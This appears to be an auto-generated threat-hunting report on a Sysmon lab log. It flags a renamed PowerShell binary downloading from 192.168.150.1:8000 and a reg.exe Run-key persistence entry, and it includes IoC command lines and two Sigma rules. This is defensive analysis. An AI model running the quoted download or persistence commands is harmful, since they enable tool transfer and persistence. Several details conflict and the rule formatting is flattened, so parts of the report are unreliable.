# Automated Threat Hunting Report

- Log: `data\raw\sysmon_test.jsonl`
- Execution Time: 2026-12-06 23:29:01
- Model: `gemini-3.5-flash-lite`
- Number of suspicious seeds evaluated: 2
- Number of events ingested into the graph: 882
- Tokens used: 10,024 input / 2,497 output

## Summary

| # | Seed | Score | Conclusion | ATT&CK | Rule Count |
|---|---|---|---|---|---|
| 1 | updater.exe | 10 | MALICIOUS (high) | T1036.003, T1059.001, T1105 | 2 |
| 2 | reg.exe | 4 | MALICIOUS (high) | T1547.001 | 0 |

## #1 updater.exe

Seed score: **10**. Indicators that led to the selection of this process:

- [risky_location] Executed from the Temp directory.
- [renamed_copy] Shares the same SHA256 hash as a legitimate `powershell.exe` but carries a different filename.
- [network_from_risky_location] Initiated a network connection.

**Conclusion: MALICIOUS** (confidence: high)

Process P6 (`updater.exe`) is, in fact, a renamed copy of `powershell.exe` executing from the Temp directory. It performed a network download operation and created PowerShell policy files to execute a script.

Behavioral chain:

1. P5 launched a child process, P6, from the Temp directory under the renamed filename `updater.exe`. 2. P6 executes a command line containing an `Invoke-WebRequest` script that connects to the IP address 192.168.150.1.
3. P6 creates a temporary policy file, `__PSScriptPolicyTest_2iwbynwv.jcn.ps1`, and establishes a TCP network connection to port 8000.

Possible benign explanation:

- This process could be the result of a legacy administrative script, or a developer testing a custom-built update tool based on PowerShell.

MITRE ATT&CK Techniques:

- **T1036.003** Masquerading: Rename System Utilities: P6 (`updater.exe`) shares the same SHA-256 hash as `powershell.exe` but is executed from the `AppData` directory.
- **T1059.001** Command and Scripting Interpreter: PowerShell: P6 utilizes a PowerShell command line to execute an `Invoke-WebRequest` command.
- **T1105** Ingress Tool Transfer: P6 initiates an outbound connection to download content from 192.168.150.1:8000. IoCs (✓ = present in data, ✗ = absent from data; "generic" = non-specific, should not be used as a sole criterion):

- ✓ process_image: `C:\Users\REM\AppData\Local\Temp\updater.exe` (P6)
- ✓ command_line: `"C:\Users\REM\AppData\Local\Temp\updater.exe" -c "Invoke-WebRequest http://192.168.150.1:8000 -UseBasicParsing \| Out-Null"` (P6)
- ✓ sha256: `b4e7bc24bf3f5c3da2eb6e9ec5ec10f90099defa91b820f2f3fc70dd9e4785c4` (P6) (generic)
- ✓ ip: `192.168.150.1` (P6)

Warnings:

- Non-specific IoC (hash shared with a legitimate process or associated with a different filename): sha256 = b4e7bc24bf3f5c3da2eb6e9ec5ec10f90099defa91b820f2f3fc70dd9e4785c4
- Non-specific IoC (hash shared with a legitimate process or associated with a different filename): sha256 = b4e7bc24bf3f5c3da2eb6e9ec5ec10f90099defa91b820f2f3fc70dd9e4785c4

Sigma Rule 1 (pySigma: valid; not yet backtested):

```yaml
title: Renamed PowerShell Execution from User-Writable Temp Directory
id: ee22b36f-bfca-4681-b12a-7be42300bfd8
status: experimental
description: Detects execution of a renamed PowerShell binary running from a user-writable temporary directory, indicated by matching file hash and suspicious command line arguments. (Auto-generated from a behavior chain. Process P6 (updater.exe) was identified in fact F1 as a renamed copy of powershell.exe running out of a user-writable directory (F2), performing masquerading and script execution.)
author: threat-hunter (auto-generated)
date: 2026/12/06
tags:
- attack.t1036.003
- attack.t1059.001
logsource: 
category: process_creation 
product: windows
detection: 
selection: 
Hashes|contains: SHA256=b4e7bc24bf3f5c3da2eb6e9ec5ec10f90099defa91b820f2f3fc70dd9e4785c4 
Image|contains: \AppData\Local\Temp\ 
filter: 
Image|endswith: \powershell.exe 
condition: selection and not filter
falsepositives:
- Legitimate administrative scripts executed from temp folders using standard tooling.
level: high
```

Sigma 2 Law (pySigma: valid; not backtested):

```yaml
title: Suspicious PowerShell Ingress Tool Transfer Connection
id: c40d8a4a-b40b-4b5c-9f1a-3f8ae6909c2a
status: experimental
description: Detects script interpreter processes establishing network connections to internal or untrusted IP addresses for ingress tool transfer. (Auto-generated from a behaviour chain. Process P6 executed an Invoke-WebRequest command connecting to an external IP address on port 8000 to perform ingress tool transfer.)
author: threat-hunter (auto-generated)
date: 2026/12/06
tags:
- attack.t1105
logsource:
category: network_connection
product: windows
detection:
selection:
Image|contains: \AppData\Local\Temp\
DestinationPort: '8000'
​​condition: selection
falsepositives:
- Development or testing activities involving local web servers on port 8000.
level: medium
```

## #2 reg.exe

Seed point: **4**. Indicator for process selection:

- [persistence_by_lolbin] creation of a persistence registry key: ...-2346498780-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\LabTest

**Conclusion: MALICIOUS** (confidence: high)

The process `powershell.exe` launched `reg.exe` to establish a Run registry key (Run key persistence).

This behavior is intended to automatically launch the `notepad.exe` application whenever a user logs into the system.

Behavioral chain:

1. P5 launches a child process, P6, with a command to manipulate the registry.
2. P6 (`reg.exe`) adds a value to the `Run` registry key to establish a persistence mechanism.

Possible benign explanation:

- A system administrator might create a legitimate `Run` key entry to automatically launch essential applications upon user login.

MITRE ATT&CK Technique:

- **T1547.001** Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder: P6 adds a value named `LabTest`, pointing to `notepad.exe`, to the `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` registry hive.

IoCs (✓ = present in data, ✗ = absent from data; "generic" = non-specific, should not be used as a sole criterion):

- ✓ command_line: `"C:\Windows\system32\reg.exe" add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabTest /t REG_SZ /d notepad.exe /f` (P6)
- ✓ registry_key: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` (P6)
- ✓ registry_value: `LabTest` (P6)

Rule generation failed: Unable to generate a valid rule.

## Important Limitations

- The "seed" is selected based on pre-programmed indicators; attacks lacking these specific indicators will not be detected.
- Conclusions are generated by a language model and may be incorrect; while IoCs have been cross-referenced with the data, human verification is required.
- Sigma rules have only been checked for syntax; please perform backtesting against benign logs before deployment.